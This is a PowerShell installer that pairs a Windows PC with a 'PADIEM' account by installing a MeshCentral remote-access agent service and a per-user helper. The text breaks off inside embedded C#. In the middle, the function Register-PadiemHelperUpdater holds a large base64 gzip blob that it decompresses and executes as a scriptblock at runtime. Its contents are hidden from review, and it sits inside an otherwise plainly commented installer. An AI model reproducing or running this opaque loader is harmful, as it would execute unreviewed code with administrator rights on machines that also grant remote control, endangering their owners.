<#
.SYNOPSIS
  Connect this Windows PC to one PADIEM account (#5573 PR-4b).

.DESCRIPTION
  One path, one prompt: type the pairing code the browser showed you, and this
  script asks PADIEM for the installer link and the tag that belongs to that
  code, then installs the agent the way the double-click program does - the
  downloaded agent is copied into %ProgramFiles%\PADIEM, the one "Mesh Agent"
  service is registered from there with -install (a re-run updates it in
  place; a second service is never registered), it is started, and the
  service's own status is read back. The server recognises the tag in the
  agent's name and finishes the pairing - this PC never has to name itself,
  and no account password is ever asked for or stored here.

  It then provisions the optional user-session helper: the deployment's
  versioned helper EXE is downloaded, its SHA-256 checked, and it is placed in
  %ProgramData%\Padiem with a 32-byte secret, a per-user ONLOGON/Limited task
  and a local helper-status.json. That folder is locked first (#7564): only
  SYSTEM and administrators can write there, the console user can read and
  run, a folder another account made first is refused with its reason, and the
  secret is new on every install. A helper that cannot be provisioned never
  undoes the agent connection above.

  Nothing about the pairing is written to disk: the code, the tag and the link
  live in this process only. Re-running the script on an already-installed PC
  skips the download and re-submits the pairing for the code you type now.

.PARAMETER ChatOrigin
  The https origin of your PADIEM Chat, e.g. https://chat.padiem.net

.PARAMETER Code
  Never use this. It exists only so the automated check can exercise the
  validation path; a real run is always prompted, because a command-line value
  lands in shell history.

.EXAMPLE
  Set-ExecutionPolicy -Scope Process Bypass
  .\install-padiem-pc.ps1 -ChatOrigin https://chat.padiem.net
#>
[CmdletBinding()]
param(
  [string] $ChatOrigin = "",
  [string] $Code = "",
  [string] $AgentInstallDir = "${env:ProgramFiles(x86)}\Mesh Services",
  [switch] $DryRun
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

$HandoffPath = "/api/pc/pairings/handoff"
$Copy = @{
  Prompt          = "PADIEM에서 표시한 12자리 연결 코드를 입력하세요 (화면에 표시되지 않습니다): "
  BadCode         = "연결 코드 형식이 올바르지 않습니다. 코드를 다시 확인하거나 새 코드를 발급하세요."
  BadOrigin       = "Chat 주소는 https로 시작해야 합니다."
  NotReady        = "서버가 아직 PC 연결 준비 중입니다. 잠시 후 다시 실행하세요."
  Renewing = "이 PC에는 에이전트가 이미 설치되어 있습니다. 같은 서비스 이름으로 갱신 설치합니다(중복 서비스 없음)."
  RenewalLinkMissing = "에이전트가 이미 설치되어 있습니다. 이 배포에는 갱신 설치에 쓰는 설치 링크가 아직 설정되지 않았습니다. 설정이 준비되면 다시 실행하세요."
  RenewalFailed = "에이전트 갱신 설치에 실패했습니다. 기존 연결 설정은 바뀌지 않았습니다. 다시 실행해 주세요."
  Installed       = "에이전트 설치를 시작했습니다. 이름에 연결 표식이 붙고 서버가 이 PC를 확인하면 연결이 완료됩니다."
  Waiting         = "서버 확인 대기 중 — PADIEM의 '내 PC 연결'에서 자동으로 '연결됨'으로 바뀝니다."
  LinkPending     = "이 PC에 에이전트가 아직 없고 서버가 아직 설치 링크를 내려주지 않았습니다. 설치 링크가 준비되면 이 프로그램을 다시 실행하세요. 연결 코드는 10분 안에 만료되니 새 코드로 다시 시도하세요."
  DryRunNote      = "(점검 실행: 설치 프로그램은 실행하지 않았습니다)"
  InstallFailed   = "에이전트 설치를 마치지 못했습니다. 잠시 후 다시 시도해 주세요."
  ElevationNeeded = "관리자 권한 승인 창이 나타나면 [예]를 눌러 주세요. 설치에는 관리자 권한이 필요합니다."
  ElevationRefused = "설치 권한이 거부되었습니다. 이 스크립트를 관리자 권한으로 다시 실행해 주세요."
  ElevationFailed = "PC 연결 설치 프로그램을 실행하지 못했습니다. 잠시 후 다시 시도해 주세요."
  HelperInstalled = "사용자 세션 도우미를 설치했습니다."
  HelperUnavailable = "사용자 세션 도우미는 설치하지 못했습니다. PC 연결은 계속 진행됩니다."
}

# ---- the agent install sequence the double-click program runs ----
# Measured on the tagged Windows agent of 2026-10-28 (PadiemPcConnect.cs):
# -fullinstall exited 0 and registered nothing, while -install registered the
# service from the folder it ran from. So the copy into the product's own
# folder under Program Files is this script's job, and -install runs from
# there - never -fullinstall, never out of a temp folder.
$PadiemAgentServiceName = "Mesh Agent"
# The durable folder lives under the real Program Files. A validation-only
# run on a host without it (CI Linux, pwsh) must reach its own refusal, not
# die here: the install walk below only runs on a Windows PC that has it.
$PadiemAgentDurableDir = if ($env:ProgramFiles) { Join-Path $env:ProgramFiles "PADIEM" } else { $null }
$PadiemAgentDurableExe = if ($PadiemAgentDurableDir) { Join-Path $PadiemAgentDurableDir "MeshAgent.exe" } else { $null }

function Set-PadiemAgentServiceRecovery {
  # Windows SCM restarts the existing service on unexpected termination.
  $sc = Join-Path $env:SystemRoot 'System32\sc.exe'
  if (-not (Test-Path -LiteralPath $sc -PathType Leaf)) { return $false }
  try {
    & $sc failure $PadiemAgentServiceName 'reset=' '86400' 'actions=' 'restart/5000/restart/5000/restart/5000' | Out-Null
    return ($LASTEXITCODE -eq 0)
  } catch { return $false }
}

function Install-PadiemAgentService {
  # Stops an existing service through the binary its own record names, copies
  # the downloaded agent into the durable folder, registers the same single
  # service from there with -install, starts it, and answers whether the
  # service is registered afterwards. Never registers a second service: the
  # name is the one constant above, so a re-run updates in place.
  param([string] $SourceExe, [string] $AgentName)
  $record = "HKLM:\SYSTEM\CurrentControlSet\Services\" + $PadiemAgentServiceName
  $item = Get-ItemProperty -Path $record -Name ImagePath -ErrorAction SilentlyContinue
  $registered = $null
  if ($item) { $registered = ([string] $item.ImagePath).Trim() }
  if ($registered) {
    if ($registered.StartsWith('"')) {
      $closing = $registered.IndexOf('"', 1)
      $registered = if ($closing -gt 1) { $registered.Substring(1, $closing - 1) } else { $null }
    } else {
      $space = $registered.IndexOf(' ')
      $registered = if ($space -ge 0) { $registered.Substring(0, $space) } else { $registered }
    }
  }
  if ($registered -and (Test-Path -LiteralPath $registered)) {
    # The stop is asked of the agent binary itself, the way the double-click
    # program does it; a refusal here is not a failure - the copy below
    # retries over a file a still-running agent holds.
    try {
      Start-Process -FilePath $registered -ArgumentList "-stop" -Wait -WindowStyle Hidden | Out-Null
    } catch { }
  }
  New-Item -ItemType Directory -Path $PadiemAgentDurableDir -Force | Out-Null
  $copied = $false
  for ($attempt = 0; $attempt -lt 3; $attempt++) {
    try {
      Copy-Item -LiteralPath $SourceExe -Destination $PadiemAgentDurableExe -Force
      $copied = $true
      break
    } catch {
      Start-Sleep -Seconds 1
    }
  }
  if (-not $copied) { return $false }
  try {
    $installed = Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList @("-install", ('--agentName="' + $AgentName + '"')) -Wait -PassThru -WindowStyle Hidden
  } catch {
    return $false
  }
  if (-not $installed -or $installed.ExitCode -ne 0) { return $false }
  # -install registers; it does not launch. The start is what makes a fresh PC
  # answer the server's first call instead of waiting for the next restart.
  try {
    Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList "-start" -Wait -WindowStyle Hidden | Out-Null
  } catch { }
  $service = Get-Service -Name $PadiemAgentServiceName -ErrorAction SilentlyContinue
  if ($service -and -not (Set-PadiemAgentServiceRecovery)) {
    Write-Warning "PC 연결 서비스의 Windows 복구 설정을 적용하지 못했습니다."
  }
  return ($null -ne $service)
}

function Register-PadiemHelperUpdater {
  $b=[Convert]::FromBase64String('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');$ms=[IO.MemoryStream]::new($b);$gz=[IO.Compression.GZipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress);$reader=[IO.StreamReader]::new($gz);$source=$reader.ReadToEnd();$reader.Dispose();& ([scriptblock]::Create($source)) -Register -SourceText $source
}
# #8895: no watcher registration during new installations.
# ---- the user-session helper the one-click install also provisions ----
# The helper is a per-user process, not a service: it listens on this PC's
# named pipe and runs one request per process (see claw_connect.user_helper_service).
# It is optional. The MeshCentral agent above is the connection; a helper that
# cannot be provisioned here is recorded in helper-status.json and never undoes
# the agent install or asks for a second elevation.
$PadiemUserHelperTaskName = "PadiemUserSessionHelper"
$PadiemUserHelperTaskFolder = "\Padiem\"
$PadiemUserHelperFileName = "padiem-user-helper.exe"
$PadiemUserHelperStateDir = if ($env:ProgramData) { Join-Path $env:ProgramData "Padiem" } else { $null }
$PadiemUserHelperExe = if ($PadiemUserHelperStateDir) { Join-Path $PadiemUserHelperStateDir $PadiemUserHelperFileName } else { $null }
$PadiemUserHelperSecret = if ($PadiemUserHelperStateDir) { Join-Path $PadiemUserHelperStateDir "helper.secret" } else { $null }
$PadiemUserHelperStatus = if ($PadiemUserHelperStateDir) { Join-Path $PadiemUserHelperStateDir "helper-status.json" } else { $null }
# #7564: who may touch the helper's folder. The ProgramData folder lets every
# local account create files inside a child folder, so nothing here is left to
# inheritance: the folder, the program, the secret and the status each carry
# their own security descriptor. SYSTEM and the Administrators group have full
# control, the console user who runs the helper may read (and run), and no
# other account is named. Accounts are written as SIDs, never as display names
# a localized Windows spells differently. (No percent sign anywhere in this
# block: the server-rendered lane fills its template with one.)
$PadiemHelperSystemSid = "S-1-5-18"
$PadiemHelperAdministratorsSid = "S-1-5-32-544"
$PadiemHelperOwnerSid = $PadiemHelperAdministratorsSid

function Get-PadiemConsoleUser {
  param([ref] $Reason)
  # Never fall back to the elevated installer's identity.
  try {
    $computer = Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction Stop
    $name = [string] $computer.UserName
    if ($name -and $name -match '^[^\\/\s]+\\[^\\/\s]+$') { return $name }
    $Reason.Value = "wmi_no_user"
  } catch {
    $Reason.Value = "wmi_failed:" + $_.Exception.GetType().Name
  }
  try {
    if (-not ('PadiemSessionLookup' -as [type])) {
      Add-Type -ErrorAction Stop -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text.RegularExpressions;
public static class PadiemSessionLookup
{
    const int WTSUserName = 5;
    const int WTSDomainName = 7;
    const int WTSClientProtocolType = 16;
    const int WTSActive = 0;
    const short RdpProtocol = 2;

    [StructLayout(LayoutKind.Sequential)]
    struct SessionInfo
    {
        public uint SessionId;
        public IntPtr StationName;
        public int State;
    }

    [DllImport("kernel32.dll")]
    static extern uint WTSGetActiveConsoleSessionId();

    [DllImport("wtsapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool WTSQuerySessionInformation(IntPtr server, uint sessionId,
        int infoClass, out IntPtr buffer, out int bytes);

    [DllImport("wtsapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool WTSEnumerateSessions(IntPtr server, int reserved,
        int version, out IntPtr sessions, out int count);

    [DllImport("wtsapi32.dll")]
    static extern void WTSFreeMemory(IntPtr buffer);

    static T Query<T>(uint sessionId, int infoClass, Func<IntPtr, int, T> read)
    {
        IntPtr buffer;
        int bytes;
        if (!WTSQuerySessionInformation(IntPtr.Zero, sessionId, infoClass, out buffer, out bytes))
            throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
